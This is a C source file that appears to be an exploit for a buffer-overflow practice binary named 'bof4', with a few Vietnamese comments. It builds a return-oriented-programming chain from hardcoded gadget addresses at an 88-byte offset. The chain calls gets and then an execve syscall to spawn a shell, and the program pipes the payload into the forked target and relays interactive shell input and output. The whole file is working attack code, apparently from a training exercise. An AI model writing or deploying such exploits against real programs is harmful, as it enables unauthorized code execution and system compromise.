#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>
#include <sys/types.h>
#include <stdint.h>

int main(void){
	uint64_t pop_rax = 0x0000000000401001;
	uint64_t pop_rdi = 0x000000000040220e;
	uint64_t pop_rsi = 0x00000000004015ae;
	uint64_t pop_rdx = 0x00000000004043e4;
	uint64_t system_call = 0x000000000040132e;
	uint64_t symbol_gets = 0x401510;
	uint64_t ret = 0x401002;
	uint64_t rw_section = 0x406c80;
	uint64_t tmp_zero = 0;
	uint64_t syscall_number = 0x3b;
	char buf[1000];

	int offset = 88;

	memset(buf,'A',offset);
	memcpy(buf+offset, &ret , 8);
	offset += 8;
	memcpy(buf+offset,&pop_rdi, 8);
	offset += 8;
	memcpy(buf+offset, &rw_section, 8);
	offset += 8;
	memcpy(buf+offset, &symbol_gets, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rax, 8);
	offset += 8;
	memcpy(buf+offset, &syscall_number, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rdi, 8);
	offset += 8;
	memcpy(buf+offset, &rw_section, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rsi, 8);
	offset += 8;
	memcpy(buf+offset, &tmp_zero, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rdx, 8);
	offset += 8;
	memcpy(buf+offset, &tmp_zero, 8);
	offset += 8;
	memset(buf+offset, 'B', 0x28);
	offset += 0x28;
	memcpy(buf+offset, &system_call, 8);
	offset += 8;

	int pipefd_in[2];
	int pipefd_out[2];

	pipe(pipefd_in);
	pipe(pipefd_out);

	pid_t process = fork();

	if(process == 0){
		close(pipefd_in[1]);
		close(pipefd_out[0]);

		dup2(pipefd_out[1],1);
		dup2(pipefd_in[0],0);
		close(pipefd_in[0]); // ghi xong rồi thì đóng nó lại.
		close(pipefd_out[1]); // tương tự.

		execl("./bof4","bof4",(char *)NULL);
	}else if(process < 0){
	
		perror("[-] Failed create a process: ");
		return -1;
	}

	close(pipefd_in[0]);
	write(pipefd_in[1],buf,offset);
	write(pipefd_in[1], "\n", 1);

	printf("[*] Send %d into the program\n", offset);
	printf("[*] Process was created has PID: %d\n",process);

	fd_set fds;
	char temp[1000]; //biến chứa chuỗi nhập đầu vào.

	while(1){
		FD_ZERO(&fds);
		FD_SET(0,&fds);
		FD_SET(pipefd_out[0],&fds);

		if(select(pipefd_out[0] + 1, &fds, NULL, NULL, NULL) < 0) break;
	
		if(FD_ISSET(0,&fds)){
			int n = read(0,temp,sizeof(temp));
			if(n <= 0) break;
			write(pipefd_in[1],temp,n);
		}

		if(FD_ISSET(pipefd_out[0], &fds)){
			int n = read(pipefd_out[0],temp,sizeof(temp));
			if(n <= 0) break;
			write(0,temp,n);
		}
} 

	int status;

	if (waitpid(process, &status, 0) == -1) {
        perror("waitpid");
        return 1;
    }

	close(pipefd_in[1]);
	close(pipefd_out[1]);
	return 0;
}
